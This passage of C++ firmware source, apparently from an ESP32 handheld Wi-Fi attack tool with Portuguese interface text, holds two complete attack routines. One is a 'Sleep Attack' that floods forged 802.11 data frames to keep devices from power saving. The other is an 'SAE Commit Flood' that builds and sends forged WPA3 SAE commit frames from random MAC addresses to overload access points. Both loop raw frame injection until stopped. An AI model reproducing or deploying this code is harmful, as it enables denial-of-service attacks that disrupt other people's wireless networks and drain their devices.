      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(10 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void sleepAttack() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("Sleep Attack");
  padprintln("");
  padprintln("Atacando power save...");

  attack_running = true;
  uint32_t count = 0;
  uint32_t last_update = millis();

  while (attack_running) {
    // Envia frames que mantem dispositivos acordados
    uint8_t keepalive[32];
    memset(keepalive, 0, sizeof(keepalive));

    keepalive[0] = 0x48; // Data frame ToDS
    keepalive[1] = 0x0B; // MoreData flag
    memset(&keepalive[4], 0xFF, 6);
    generateRandomMac(&keepalive[10]);
    memcpy(&keepalive[16], &keepalive[10], 6);

    esp_wifi_80211_tx(WIFI_IF_AP, keepalive, 24, false);
    count++;

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("Sleep Attack");
      padprintln("");
      padprintln("Frames enviados: " + String(count));
      padprintln("");
      tft.setTextColor(TFT_YELLOW);
      padprintln("Dispositivos nao");
      padprintln("podem dormir");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(20 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}

void saeCommitFlood() {
  if (!initAdvancedAttackMode())
    return;

  drawMainBorderWithTitle("SAE Commit Flood");
  padprintln("");
  padprintln("Flood WPA3 SAE...");

  attack_running = true;
  uint32_t count = 0;
  uint32_t last_update = millis();

  while (attack_running) {
    // SAE Commit frame simulado
    uint8_t sae_commit[80];
    memset(sae_commit, 0, sizeof(sae_commit));

    // Authentication frame
    sae_commit[0] = 0xB0;
    sae_commit[1] = 0x00;
    memset(&sae_commit[4], 0xFF, 6);
    generateRandomMac(&sae_commit[10]);
    memcpy(&sae_commit[16], &sae_commit[10], 6);

    // Auth algo = SAE (3)
    sae_commit[24] = 0x00;
    sae_commit[25] = 0x00;
    sae_commit[26] = 0x03;
    sae_commit[27] = 0x00;

    // Transaction = Commit (1)
    sae_commit[28] = 0x01;
    sae_commit[29] = 0x00;

    // Status = 0
    sae_commit[30] = 0x00;
    sae_commit[31] = 0x00;

    // SAE elements (fake)
    for (int i = 32; i < 80; i++) {
      sae_commit[i] = random(0, 256);
    }

    esp_wifi_80211_tx(WIFI_IF_AP, sae_commit, 80, false);
    count++;

    if (millis() - last_update > 500) {
      drawMainBorderWithTitle("SAE Commit Flood");
      padprintln("");
      padprintln("Commits: " + String(count));
      padprintln("");
      tft.setTextColor(TFT_RED);
      padprintln("Ataque WPA3");
      padprintln("Pode afetar APs");
      padprintln("com implementacao");
      padprintln("vulneravel");
      tft.setTextColor(willyConfig.priColor);
      padprintln("");
      padprintln("ESC para parar");
      last_update = millis();
    }

    if (check(EscPress))
      attack_running = false;
    vTaskDelay(5 / portTICK_PERIOD_MS);
  }

  deinitAdvancedAttackMode();
  returnToMenu = true;
}
